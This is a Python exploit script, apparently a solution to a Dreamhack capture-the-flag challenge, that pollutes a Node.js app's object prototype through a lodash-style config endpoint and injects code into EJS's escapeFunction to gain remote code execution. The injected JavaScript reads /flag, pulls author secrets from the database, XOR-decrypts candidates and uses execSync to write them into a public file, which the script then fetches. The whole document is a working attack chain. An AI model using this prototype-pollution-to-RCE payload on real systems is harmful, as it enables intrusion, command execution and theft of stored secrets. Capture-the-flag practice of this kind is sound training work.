import requests
import base64

url = 'http://host3.dreamhack.games:17965/'
s = requests.Session()

# lodash pp + ejs code injection rce
payload = '''
1; 

(async () => {
    const fs = process.mainModule.require('fs')
    const cp = process.mainModule.require('child_process')
    const Author = process.mainModule.require('/app/models/Author')

    const enc = fs.readFileSync('/flag')
    const authors = await Author.find({}).lean();

    let cands = []

    for (const author of authors) {
        const key = Buffer.from(author.secret, 'hex')

        const result = Buffer.from(enc)

        for (let i = 0; i < result.length; i++) {
            result[i] ^= key[i % key.length]
        }

        cands.push(result.toString('base64'))
    }

    cp.execSync(`echo ${cands.join(' ')} > /app/public/result.txt`)
})()

return 'a'
'''.strip()

res = s.post(f'{url}/config', json={
    "config_name": [
        ["constructor", "prototype", "view options", "client"],
        ["constructor", "prototype", "view options", "escapeFunction"]
    ],
    "value": [
        True,
        payload
    ]
})

assert res.text.lower() == 'ok'

# trigger ejs rce
res = s.get(url)

# get decrypted candidates
res = s.get(f'{url}/result.txt')

cands = [base64.b64decode(c) for c in res.text.split(' ')]

for cand in cands:
    if cand.startswith(b'DH{'):
        print("Flag:", cand.decode())